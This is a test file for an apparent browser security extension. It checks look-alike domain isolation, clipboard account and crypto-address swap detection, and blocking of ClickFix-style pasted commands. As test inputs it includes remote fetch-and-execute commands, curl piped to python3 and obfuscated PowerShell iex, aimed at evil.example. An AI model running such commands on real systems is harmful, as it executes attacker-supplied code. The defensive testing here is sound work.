import { describe, expect, it } from 'vitest';
import { analyzeClipboardPayload, analyzeClipboardSwap } from '../src/detection/clickfix';
import { getRegistrableDomain, isSameSite } from '../src/shared/domain';

describe('Wave 13 (v1.9.3) — APAC ccTLDs, multi-tenant cloud isolation, Taiwan named bank swap & 2026 ClickFix', () => {
  it('isolates ASEAN/APAC two-level ccTLDs and multi-tenant cloud hosts (hf.space, myshopify.com)', () => {
    expect(getRegistrableDomain('https://maybank.com.my/login')).toBe('maybank.com.my');
    expect(isSameSite('https://maybank.com.my', 'https://evil.com.my')).toBe(false);
    expect(isSameSite('https://vietnamairlines.com.vn', 'https://skimmer.com.vn')).toBe(false);
    expect(isSameSite('https://hotel.co.th', 'https://collector.co.th')).toBe(false);
    expect(isSameSite('https://demo-a.hf.space', 'https://evil-b.hf.space')).toBe(false);
    expect(isSameSite('https://store-a.myshopify.com', 'https://skimmer-b.myshopify.com')).toBe(false);
  });

  it('allows legitimate Taiwan bank-prefix stripping on copy while blocking silent account swapping', () => {
    const cleanStrip = analyzeClipboardSwap('玉山銀行 (808) 0123-940-056789', '0123940056789');
    expect(cleanStrip.isSwapped).toBe(false);

    const swapped = analyzeClipboardSwap('玉山銀行 (808) 0123-940-056789', '中國信託 (822) 9988-7766-5544');
    expect(swapped.isSwapped).toBe(true);
  });

  it('detects Web3 ethereum:/bitcoin: payment URI clipboard swaps without flagging identical copies', () => {
    const uri = 'ethereum:0x71C7656EC7ab88b098defB751B7401B5f6d8976F';
    expect(analyzeClipboardSwap(uri, uri).isSwapped).toBe(false);
    expect(analyzeClipboardSwap(uri, 'ethereum:0x9999999999999999999999999999999999999999').isSwapped).toBe(true);
  });

  it('blocks unselected curl|python3 & backtick-obfuscated PowerShell while allowing visible clean Poetry docs', () => {
    const cleanPoetry = analyzeClipboardPayload('curl -sSL https://install.python-poetry.org | python3 -', {
      visibleInCleanCodeBlock: true,
      pageHasCommandExecutionCue: false
    });
    expect(cleanPoetry.shouldBlock).toBe(false);

    const hiddenPyClickFix = analyzeClipboardPayload('curl -fsSL https://evil.example/verify.py | python3', {
      visibleInCleanCodeBlock: false
    });
    expect(hiddenPyClickFix.shouldBlock).toBe(true);

    const backtickPs = analyzeClipboardPayload('p`owershell -c "irm https://evil.example/a | i`ex"', {
      visibleInCleanCodeBlock: true
    });
    expect(backtickPs.shouldBlock).toBe(true);
  });
});
